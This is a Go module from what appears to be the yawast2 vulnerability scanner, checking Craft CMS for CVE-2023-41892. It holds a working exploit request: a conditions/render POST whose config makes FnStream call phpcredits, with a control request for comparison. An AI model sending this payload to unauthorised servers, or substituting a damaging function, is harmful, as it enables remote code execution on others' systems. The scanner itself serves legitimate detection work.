package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(CraftCMS{}) }

const ruleCraftConditions = "app.craftcms.cve-2023-41892"

// craftCredits is phpcredits()'s heading.
const craftCredits = "<h1>PHP Credits</h1>" //nolint:gosec // a page heading, not a credential

// CraftCMS checks Craft CMS for CVE-2023-41892 (4.0.0-RC1 to 4.4.14):
// its conditions/render action, open to anyone, builds a condition from
// the request's config, and Yii attaches whatever behavior the config
// names ("as <name>"), with any class and properties, so anyone builds
// objects of their choosing; with Guzzle's FnStream, whose destructor
// calls a function it's given, they run code.
//
// On a site that names itself Craft (X-Powered-By: Craft CMS), it posts
// the action twice: a plain user condition (control), then one with an
// FnStream behavior whose close function is phpcredits, which prints
// PHP's credits page and does nothing else. The credits in the second
// answer and not the first mean the object was built and its function
// called. 4.4.15 refuses the config (400).
type CraftCMS struct{}

func (CraftCMS) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.craftcms",
		Name: "Craft CMS conditions/render remote code execution (CVE-2023-41892)",
		Description: "On Craft CMS, posts conditions/render with a behavior that builds Guzzle's FnStream to call " +
			"phpcredits (which only prints PHP's credits): the credits in the answer, and not in a control's, mean " +
			"anyone runs code.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "craftcms", "php", "rce"},
		Rules:         []string{ruleCraftConditions},
	}
}

func (CraftCMS) Run(ctx context.Context, env *engine.Env) error {
	home, err := env.HTTP.Get(ctx, env.Target.String())
	if err != nil || !strings.Contains(home.Response.Header.Get("X-Powered-By"), "Craft CMS") {
		return nil
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/index.php"}).String()
	const field = `yw[userCondition]`
	send := func(config string) *httpx.Exchange {
		form := url.Values{"action": {"conditions/render"}, field: {`craft\elements\conditions\users\UserCondition`}, "config": {config}}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	ctl := send(`{"name":"` + field + `"}`)
	if ctl == nil || strings.Contains(string(ctl.Body), craftCredits) {
		return nil
	}
	payload := `{"name":"` + field + `","as yawast":{"class":"\\GuzzleHttp\\Psr7\\FnStream","__construct()":[{"close":null}],"_fn_close":"phpcredits"}}`
	ex := send(payload)
	if ex == nil || !strings.Contains(string(ex.Body), craftCredits) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = craftCredits
	ev.Related = append(ev.Related, ctl.Exchange("The control: a plain condition, no credits"))
	ev.Data = map[string]string{"shown": "conditions/render built Guzzle's FnStream from the request's config (an \"as\" " +
		"behavior) and its destructor called phpcredits: PHP's credits page is in the answer, and not in the control's"}
	env.Emit(finding.Finding{RuleID: ruleCraftConditions, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "config", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
